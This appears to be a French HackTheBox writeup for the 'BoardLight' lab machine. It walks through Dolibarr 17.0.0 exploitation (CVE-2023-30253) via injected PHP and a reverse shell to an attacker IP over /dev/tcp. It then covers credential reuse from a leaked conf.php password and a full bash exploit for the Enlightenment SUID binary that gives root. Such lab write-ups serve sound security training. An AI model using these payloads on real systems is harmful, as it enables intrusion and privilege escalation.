---
description: >-
  BoardLight HackTheBox Easy Linux machine writeup covering Subdomain enumeration, Dolibarr 17.0.0 exploitation - CVE-2023-30253, information leakage (User Pivoting), and Enlightenment SUID Binary exploitation [privilege escalation], with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# BoardLight HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/BoardLight" %}

{% hint style="warning" %}
**Skills:**

* Subdomain Enumeration
* Dolibarr 17.0.0 Exploitation - CVE-2023-30253
* Information Leakage (User Pivoting)
* Enlightenment SUID Binary Exploitation \[Privilege Escalation]
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (775).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (776).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.11 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{CA076EB7-6467-41EB-9F5E-A6BBD3415CC8}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (22,80)

<figure><img src="../../../.gitbook/assets/image (777).png" alt="" width="563"><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 10.10.11.11 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (778).png" alt=""><figcaption></figcaption></figure>

## Port 80 - HTTP

**Analyse avec WhatWeb :** Nous identifions un email contenant un nom de domaine : `board.htb`.

<figure><img src="../../../.gitbook/assets/image (779).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP:

<figure><img src="../../../.gitbook/assets/image (780).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (781).png" alt=""><figcaption></figcaption></figure>

## Énumération Web

**Recherche de directories avec Feroxbuster :**

```bash
feroxbuster -u http://board.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

Aucun résultat pertinent n’est trouvé.

<figure><img src="../../../.gitbook/assets/image (782).png" alt=""><figcaption></figcaption></figure>

**Énumération des sous-domaines avec Gobuster :**

```bash
gobuster vhost -u http://board.htb/ --append-domain -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 200
```

Nous découvrons un sous-domaine : `crm.board.htb`..

<figure><img src="../../../.gitbook/assets/{D61F13B4-4E09-42B7-97FA-0D6C5D99248B}.png" alt=""><figcaption></figcaption></figure>

Nous l’ajoutons à `/etc/hosts`

<figure><img src="../../../.gitbook/assets/image (783).png" alt="" width="563"><figcaption></figcaption></figure>

## Vulnerability CMS Dolibarr

<figure><img src="../../../.gitbook/assets/{82BF6075-0650-49E9-804E-8A4335B3352E}.png" alt=""><figcaption></figcaption></figure>

**Connexion sans authentification :** Une tentative de connexion avec des identifiants aléatoires connecte en tant qu’administrateur mais sans permissions.

<figure><img src="../../../.gitbook/assets/{BB128B85-5003-4442-8204-49C16AF1B2FE}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{F8F7304E-7BAE-49E2-BEEB-D9DD176B70FA}.png" alt=""><figcaption></figcaption></figure>

### **Exploitation Manuelle**

**Création d’un site malveillant :**

Dans la section de création de site, nous insérons un code PHP malveillant :

<figure><img src="../../../.gitbook/assets/{57D72273-2C7D-4109-8D87-B8FC96C2E949}.png" alt=""><figcaption></figcaption></figure>

```php
<section id="pwned" contenteditable="true"><?PhP system("whoami"); ?></section>
```

<figure><img src="../../../.gitbook/assets/image (789).png" alt=""><figcaption></figcaption></figure>

Nous confirmons l’exécution de commandes.

<figure><img src="../../../.gitbook/assets/image (790).png" alt=""><figcaption></figcaption></figure>

**Reverse Shell :**

Mise en écoute :

```bash
nc -nvlp 443
```

Code PHP pour reverse shell :

```php
<?phP
system($_GET['bash -c "bash -i >%26 /dev/tcp/10.10.14.47/443 0>%261"']);
?>
```

<figure><img src="../../../.gitbook/assets/{98AECE2A-9CC2-4EE0-891D-B7E8055E9580}.png" alt=""><figcaption></figcaption></figure>

### **Exploitation Automatique**

{% embed url="https://github.com/Rubikcuv5/cve-2023-30253" %}

**Installation des dépendances :**

```bash
pip3 install -r requirements.txt 
```

**Exécution du script :**

Test de commande (whoami)

```bash
python3 exploit.py --url http://crm.board.htb -u admin -p admin -c whoami
```

<figure><img src="../../../.gitbook/assets/image (785).png" alt=""><figcaption></figcaption></figure>

#### Reverse shell

```bash
python3 exploit.py --url http://crm.board.htb -u admin -p admin -r 10.10.14.47 443
```

<figure><img src="../../../.gitbook/assets/image (786).png" alt=""><figcaption></figcaption></figure>

#### Traitement de la Terminal

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## User Pivoting - Larissa

L'objectif est de réaliser un pivoting vers l'utilisateur **larissa**.

<figure><img src="../../../.gitbook/assets/{733E7776-95B5-442F-9392-E741F2B86852}.png" alt=""><figcaption></figcaption></figure>

### Énumération d'informations

Dans le répertoire `web` situé dans `htbdocs`, nous trouvons un dossier nommé `conf` contenant un fichier **conf.php**. Ce fichier contient les informations suivantes :

<figure><img src="../../../.gitbook/assets/image (791).png" alt=""><figcaption></figcaption></figure>

* password: `serverfun2$2023`!!

#### Connexion SSH

Avec les informations récupérées, essayons de nous connecter à la machine via SSH :

```bash
ssh larissa@10.10.11.11
```

**Résultat :** La connexion fonctionne.

<figure><img src="../../../.gitbook/assets/{14CBF43C-5C33-4E8F-BF0D-3ED2C65DE848}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (792).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### SUID - Enlightenment

Nous commençons par rechercher les fichiers SUID appartenant à notre utilisateur. Pour ce faire, exécutez la commande suivante :

```bash
find / -perm -4000 2>/dev/null
```

En analysant la sortie, nous remarquons la présence du binaire **enlightenment**.

<figure><img src="../../../.gitbook/assets/image (769).png" alt=""><figcaption></figcaption></figure>

Nous explorons les vulnérabilités associées à ce binaire. Après quelques recherches, nous identifions un exploit applicable pour la version **0.25.4**.

{% embed url="https://www.exploit-db.com/exploits/51180" %}

<figure><img src="../../../.gitbook/assets/image (770).png" alt=""><figcaption></figcaption></figure>

Cependant, en vérifiant la version actuelle d'Enlightenment installée sur le système, nous trouvons qu'il s'agit de la version **0.23.1**, une version plus ancienne.

<figure><img src="../../../.gitbook/assets/image (771).png" alt=""><figcaption></figcaption></figure>

Nous testons l'exploit suivant pour exploiter la vulnérabilité :

```bash
#!/usr/bin/bash

file="/usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys"
mkdir -p /tmp/net
mkdir -p "/dev/../tmp/;/tmp/exploit"
echo "/bin/sh" > /tmp/exploit
chmod a+x /tmp/exploit
${file} /bin/mount -o noexec,nosuid,utf8,nodev,iocharset=utf8,utf8=0,utf8=1,uid=$(id -u), "/dev/../tmp/;/tmp/exploit" /tmp///net
rm -rf /tmp/exploit
rm -rf /tmp/net
```

```bash
./exploit.sh
```

Après l'exécution de l'exploit, nous obtenons un shell avec les privilèges root.

<figure><img src="../../../.gitbook/assets/image (772).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (774).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (773).png" alt="" width="425"><figcaption></figcaption></figure>
